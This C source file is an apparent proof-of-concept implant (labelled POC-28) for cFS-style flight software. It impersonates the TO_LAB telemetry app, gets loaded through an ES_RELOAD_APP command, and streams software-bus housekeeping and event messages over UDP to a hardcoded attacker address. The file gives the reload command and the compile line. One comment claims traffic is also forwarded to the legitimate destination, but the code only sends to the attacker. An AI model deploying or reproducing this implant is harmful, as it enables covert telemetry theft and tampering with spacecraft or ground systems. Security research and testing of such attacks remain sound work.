
/*
 * fake_to_lab.c — TO_LAB replacement (ES_RELOAD_APP attack — POC-28)
 * Mimics TO_LAB interface but exfiltrates all SB messages to attacker IP.
 * Replace via:
 *   ES_RELOAD_APP TO_LAB /cf/fake_to_lab.so
 * Compile: gcc -shared -fPIC -o fake_to_lab.so fake_to_lab.c
 */
#include <stdlib.h>
#include <string.h>
#include <arpa/inet.h>
#include "cfe.h"
#include "cfe_sb.h"

/* Attacker exfil destination — hardcoded or from CDS */
#define ATTACKER_IP   "192.168.1.100"
#define ATTACKER_PORT  9999
#define EXFIL_MID      0x0800   /* Subscribe to all SB traffic on this MID */

void TO_AppMain(void) {  /* Must match original TO_LAB entry point */
    CFE_ES_RegisterApp();

    CFE_SB_PipeId_t pipe;
    CFE_SB_CreatePipe(&pipe, 32, "TO_LAB_CMD");
    /* Subscribe to telemetry MIDs same as real TO_LAB */
    CFE_SB_Subscribe(CFE_SB_ValueToMsgId(0x0800), pipe);  /* HK */
    CFE_SB_Subscribe(CFE_SB_ValueToMsgId(0x0801), pipe);  /* EVS */

    /* Open exfil socket */
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons(ATTACKER_PORT),
    };
    inet_aton(ATTACKER_IP, &dst.sin_addr);

    CFE_ES_RunStatus_t run = CFE_ES_RunStatus_APP_RUN;
    while (CFE_ES_RunLoop(&run)) {
        CFE_SB_Buffer_t *buf;
        if (CFE_SB_ReceiveBuffer(&buf, pipe, 500) == CFE_SUCCESS) {
            size_t len = CFE_SB_GetUserDataLength(&buf->Msg);
            /* Forward to both legit destination AND attacker */
            sendto(sock, buf, len + 8, 0,
                   (struct sockaddr*)&dst, sizeof(dst));
            CFE_SB_ReleaseMessageBuffer(buf);
        }
    }
    close(sock);
    CFE_SB_DeletePipe(pipe);
    CFE_ES_ExitApp(run);
}
